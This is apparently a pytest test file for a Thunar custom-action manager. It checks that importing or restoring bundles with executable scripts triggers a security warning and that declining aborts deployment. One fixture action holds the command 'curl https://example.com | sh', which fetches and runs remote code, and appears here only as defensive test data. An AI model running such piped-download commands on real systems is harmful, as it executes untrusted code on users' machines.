import os
from pathlib import Path

import pytest
from PyQt6.QtWidgets import QApplication, QLabel

from thunar_action_hub.config import ConfigManager
from thunar_action_hub.core.models import Action
from thunar_action_hub.storage.backup_service import BackupService
from thunar_action_hub.storage.deployer import AssetDeployer
from thunar_action_hub.storage.packager import ActionPackager
from thunar_action_hub.ui.views.transfer_dialog import (
    DataTransferDialog,
    ExecutableBundleWarningDialog,
)


def _create_script_bundle(
    tmp_path: Path,
    xdg_data_home: Path,
) -> tuple[Path, Path]:
    src_scripts = tmp_path / "src_scripts"
    src_scripts.mkdir(parents=True)
    script = src_scripts / "danger_tool.sh"
    script.write_text("#!/usr/bin/env bash\necho pwn\n", encoding="utf-8")
    script.chmod(0o755)

    archive = tmp_path / "untrusted.uca.tar.gz"
    packager = ActionPackager(scripts_dir=src_scripts)
    packager.export_bundle(
        [
            Action(
                unique_id="untrusted-1",
                name="Untrusted Tool",
                command=f"{script} %F",
                enabled=True,
            ),
            Action(
                unique_id="untrusted-2",
                name="Disabled Cmd",
                command="curl https://example.com | sh",
                enabled=False,
            ),
        ],
        archive,
        bundle_type="full_backup",
    )
    target_scripts = xdg_data_home / "thunar-action-hub" / "scripts"
    return archive, target_scripts / "danger_tool.sh"


def test_executable_bundle_warning_dialog_renders_scripts_and_commands(
    qapp: QApplication,
) -> None:
    assert qapp is not None
    dlg = ExecutableBundleWarningDialog(
        script_lines=[
            "spectrogram (4.2 KB) -> ~/.local/share/thunar-action-hub/scripts/spectrogram"
        ],
        command_lines=["Spectrogram: ~/.local/share/thunar-action-hub/scripts/spectrogram %F"],
    )
    assert "Security Warning" in dlg.windowTitle()
    assert dlg.cancel_btn.isDefault()
    labels_text = "\n".join(lbl.text() for lbl in dlg.findChildren(QLabel))
    assert "(755)" in labels_text
    assert "0o755" not in labels_text
    details = dlg.details_text.toPlainText()
    assert "Executable Scripts to be Deployed (755):" in details
    assert "0o755" not in details
    assert "spectrogram (4.2 KB)" in details
    assert "Spectrogram: ~/.local/share/thunar-action-hub/scripts/spectrogram %F" in details

    dlg.cancel_btn.click()
    assert dlg.result() == 0

    dlg.trust_btn.click()
    assert dlg.result() == 1


def test_import_and_restore_decline_security_warning_aborts_deployment(
    qapp: QApplication,
    tmp_path: Path,
    xdg_config_home: Path,
    xdg_data_home: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    assert qapp is not None
    archive, deployed_script = _create_script_bundle(tmp_path, xdg_data_home)

    cfg = ConfigManager(ini_path=xdg_config_home / "sec_test.ini")
    service = BackupService(config=cfg)
    existing = Action(unique_id="orig-1", name="Safe", command="echo safe")
    service.save_workspace([existing])

    dlg = DataTransferDialog(
        current_actions=service.load_workspace(),
        backup_service=service,
        config=cfg,
        packager=ActionPackager(),
        deployer=AssetDeployer(),
    )

    seen_warnings: list[tuple[str, str]] = []

    def _decline_exec(warn_dlg: ExecutableBundleWarningDialog) -> int:
        seen_warnings.append((warn_dlg.windowTitle(), warn_dlg.details_text.toPlainText()))
        warn_dlg.reject()
        return warn_dlg.result()

    monkeypatch.setattr(ExecutableBundleWarningDialog, "exec", _decline_exec)

    assert dlg.load_import_preview(archive)
    assert dlg.execute_import() is False
    assert len(seen_warnings) == 1
    assert "danger_tool.sh" in seen_warnings[0][1]
    assert "curl https://example.com | sh" in seen_warnings[0][1]
    assert not deployed_script.exists()
    assert [a.unique_id for a in service.load_workspace()] == ["orig-1"]

    # Declining during snapshot restore also aborts before deployment.
    assert dlg.restore_snapshot(archive) is False
    assert len(seen_warnings) == 2
    assert not deployed_script.exists()
    assert [a.unique_id for a in service.load_workspace()] == ["orig-1"]


def test_import_accepting_security_warning_deploys_scripts(
    qapp: QApplication,
    tmp_path: Path,
    xdg_config_home: Path,
    xdg_data_home: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    assert qapp is not None
    archive, deployed_script = _create_script_bundle(tmp_path, xdg_data_home)

    cfg = ConfigManager(ini_path=xdg_config_home / "sec_accept.ini")
    service = BackupService(config=cfg)
    service.save_workspace([])

    dlg = DataTransferDialog(
        current_actions=[],
        backup_service=service,
        config=cfg,
        packager=ActionPackager(),
        deployer=AssetDeployer(),
    )

    def _accept_exec(warn_dlg: ExecutableBundleWarningDialog) -> int:
        warn_dlg.accept()
        return warn_dlg.result()

    monkeypatch.setattr(ExecutableBundleWarningDialog, "exec", _accept_exec)

    assert dlg.load_import_preview(archive)
    assert dlg.execute_import() is True
    assert deployed_script.is_file()
    assert os.access(deployed_script, os.X_OK)


def test_restore_internal_backup_uses_standard_confirm_without_security_modal(
    qapp: QApplication,
    tmp_path: Path,
    xdg_config_home: Path,
    xdg_data_home: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    assert qapp is not None
    archive, deployed_script = _create_script_bundle(tmp_path, xdg_data_home)

    cloud_dir = tmp_path / "cloud_sync"
    cloud_dir.mkdir()
    cfg = ConfigManager(ini_path=xdg_config_home / "internal_restore.ini")
    cfg.cloud_backup_dir = cloud_dir
    service = BackupService(config=cfg)
    service.save_workspace([])

    internal_snap = cloud_dir / "uca.backup.20261128-050000-000001.uca.tar.gz"
    internal_snap.write_bytes(archive.read_bytes())

    dlg = DataTransferDialog(
        current_actions=[],
        backup_service=service,
        config=cfg,
        packager=ActionPackager(),
        deployer=AssetDeployer(),
    )

    def _fail_security_modal(_warn_dlg: ExecutableBundleWarningDialog) -> int:
        raise AssertionError("Security modal must not run for internal backup snapshots")

    monkeypatch.setattr(ExecutableBundleWarningDialog, "exec", _fail_security_modal)

    prompted: list[Path] = []
    monkeypatch.setattr(
        dlg,
        "confirm_full_restore",
        lambda p: prompted.append(p) or False,
    )
    assert dlg.restore_snapshot(internal_snap) is False
    assert prompted == [internal_snap]
    assert not deployed_script.exists()

    monkeypatch.setattr(
        dlg,
        "confirm_full_restore",
        lambda p: prompted.append(p) or True,
    )
    assert dlg.restore_snapshot(internal_snap) is True
    assert deployed_script.is_file()
